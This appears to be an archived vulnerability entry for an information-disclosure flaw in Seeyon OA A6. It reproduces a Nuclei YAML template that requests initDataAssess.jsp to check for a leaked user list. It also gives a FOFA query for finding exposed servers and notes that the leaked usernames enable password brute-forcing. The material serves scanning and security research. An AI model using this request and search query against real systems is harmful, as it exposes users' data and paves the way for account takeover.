---
title: 'seeyon-initdata-exposure: Seeyon OA A6 initDataAssess.jsp - Information Disclosure'
cve: ''
severity: 中危
type: ''
vendor: 致远
product: Seeyon OA A6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/seeyon-initdata-exposure.yaml
biupoc_url: https://poc.biu.life/ti/Auj-COsrU3KzQKkXrrKScxz_m-Xwh9qB-KS-4iC0pLfq3zgGp1fomQ-vfU4BB9e95jeYyGBSAqnjjoAPcbA2kO3pSLSX_A-fncAOBTDKMd6HyK7XgjMeO5MU8PRXkf0
references:
- https://github.com/H4K6/Goby-POC/blob/main/Seeyon_OA_A6_initDataAssess.jsp_User_information_leakage.json
- https://blog.csdn.net/2401_87438300/article/details/142443991
- https://github.com/emadshanab/Goby_POC10/blob/main/README.md
- https://blog.csdn.net/nft7creator/article/details/152648943
---

# seeyon-initdata-exposure: Seeyon OA A6 initDataAssess.jsp - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Auj-COsrU3KzQKkXrrKScxz_m-Xwh9qB-KS-4iC0pLfq3zgGp1fomQ-vfU4BB9e95jeYyGBSAqnjjoAPcbA2kO3pSLSX_A-fncAOBTDKMd6HyK7XgjMeO5MU8PRXkf0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Seeyon OA A6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Seeyon OA A6 initDataAssess.jsp has leaked user sensitive information, attacker can use the obtained username to blast the user's password to enter the background for further attacks.

## PoC

```yaml
id: seeyon-initdata-exposure

info:
  name: Seeyon OA A6 initDataAssess.jsp - Information Disclosure
  author: SleepingBag945
  severity: medium
  description: |
    Seeyon OA A6 initDataAssess.jsp has leaked user sensitive information, attacker can use the obtained username to blast the user's password to enter the background for further attacks.
  reference:
    - https://github.com/achuna33/MYExploit/blob/8ffbf7ee60cbd77ad90b0831b93846aba224ab29/src/main/java/com/achuna33/Controllers/SeeyonController.java
    - https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA%20A6%20initDataAssess.jsp%20%E7%94%A8%E6%88%B7%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="yyoa" && app="致远互联-OA"
  tags: seeyon,oa,info-leak,vuln

http:
  - raw:
      - |
        GET /yyoa/assess/js/initDataAssess.jsp HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "personList"
          - "personHash.Add"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100ce4822742c6f1fdfefba58b4ad229f0d9d5855460932c0b29d2a3802d21666ce022028f1177a78a60d674eab869ff74396bf00b39661f7c3a5afb65e3253cba0ce5f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_seeyon-initdata-exposure-seeyon-oa-a6-initdataassess-jsp-information-disclosure.yaml`](../../pocs/2025/2025_seeyon-initdata-exposure-seeyon-oa-a6-initdataassess-jsp-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/seeyon-initdata-exposure.yaml
- https://github.com/H4K6/Goby-POC/blob/main/Seeyon_OA_A6_initDataAssess.jsp_User_information_leakage.json
- https://blog.csdn.net/2401_87438300/article/details/142443991
- https://github.com/emadshanab/Goby_POC10/blob/main/README.md
- https://blog.csdn.net/nft7creator/article/details/152648943
